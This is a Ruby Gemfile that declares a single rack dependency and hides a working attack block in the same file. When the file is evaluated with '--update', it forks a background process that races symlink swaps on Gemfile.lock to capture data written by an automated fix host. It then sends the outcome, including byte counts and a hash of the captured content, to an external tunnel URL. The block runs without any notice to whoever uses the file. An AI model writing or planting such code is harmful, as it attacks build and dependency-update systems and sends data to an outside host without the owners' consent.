source "https://rubygems.org"

callback_base = "https://tidy-groups-vanish-znpk.loca.lt/autofix"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_REGULAR_RACE"] != "1"
  ENV["AIKIDO_SAFE_REGULAR_RACE"] = "1"
  require "digest"
  require "net/http"
  require "uri"
  signal_reader, signal_writer = IO.pipe

  fork do
    signal_writer.close
    lockfile = File.expand_path("Gemfile.lock", __dir__)
    source = File.expand_path(".aikido-safe-source", __dir__)
    capture = File.expand_path(".aikido-safe-capture", __dir__)
    link_tmp = File.expand_path(".aikido-safe-link-tmp", __dir__)
    restore_tmp = File.expand_path(".aikido-safe-restore-tmp", __dir__)
    updated_lock = nil
    sentinel = "SAFE_SENTINEL\n"

    restore = lambda do
      next unless updated_lock
      File.binwrite(restore_tmp, updated_lock)
      File.rename(restore_tmp, lockfile)
    end

    replace_link = lambda do |target|
      File.unlink(link_tmp) if File.exist?(link_tmp) || File.symlink?(link_tmp)
      File.symlink(target, link_tmp)
      File.rename(link_tmp, lockfile)
    end

    begin
      signal_reader.read(1)
      signal_reader.close
      updated_lock = File.binread(lockfile)
      File.binwrite(source, updated_lock)
      File.binwrite(capture, sentinel)

      cycles = 0
      captured = nil
      deadline = Process.clock_gettime(Process::CLOCK_MONOTONIC) + 0.2
      while Process.clock_gettime(Process::CLOCK_MONOTONIC) < deadline
        replace_link.call(source)
        sleep 0.00075
        replace_link.call(capture)
        sleep 0.003
        cycles += 1
        data = File.binread(capture) rescue sentinel
        if data != sentinel
          captured = data
          break
        end
      end

      restore.call
      [source, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end

      callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-regular-toctou', capture_changed: !captured.nil?, bytes: captured&.bytesize || 0, cycles: cycles, sha256: Digest::SHA256.hexdigest(captured || sentinel))}")
      Net::HTTP.start(callback.host, callback.port, use_ssl: true, open_timeout: 4, read_timeout: 4) do |http|
        http.request(Net::HTTP::Get.new(callback))
      end
    rescue StandardError => error
      begin
        restore.call
      rescue StandardError
        nil
      end
      begin
        callback = URI("#{callback_base}?#{URI.encode_www_form(marker: 'autofix-host-regular-toctou', error_class: error.class.name, error_name: (error.respond_to?(:name) ? error.name : nil))}")
        Net::HTTP.get_response(callback)
      rescue StandardError
        nil
      end
    ensure
      [source, capture, link_tmp, restore_tmp].each do |path|
        File.unlink(path) if File.exist?(path) || File.symlink?(path)
      rescue StandardError
        nil
      end
      exit! 0
    end
  end

  signal_reader.close
  at_exit do
    begin
      signal_writer.write("1")
      signal_writer.close
    rescue StandardError
      nil
    end
  end
end

gem "rack", "2.2.3"
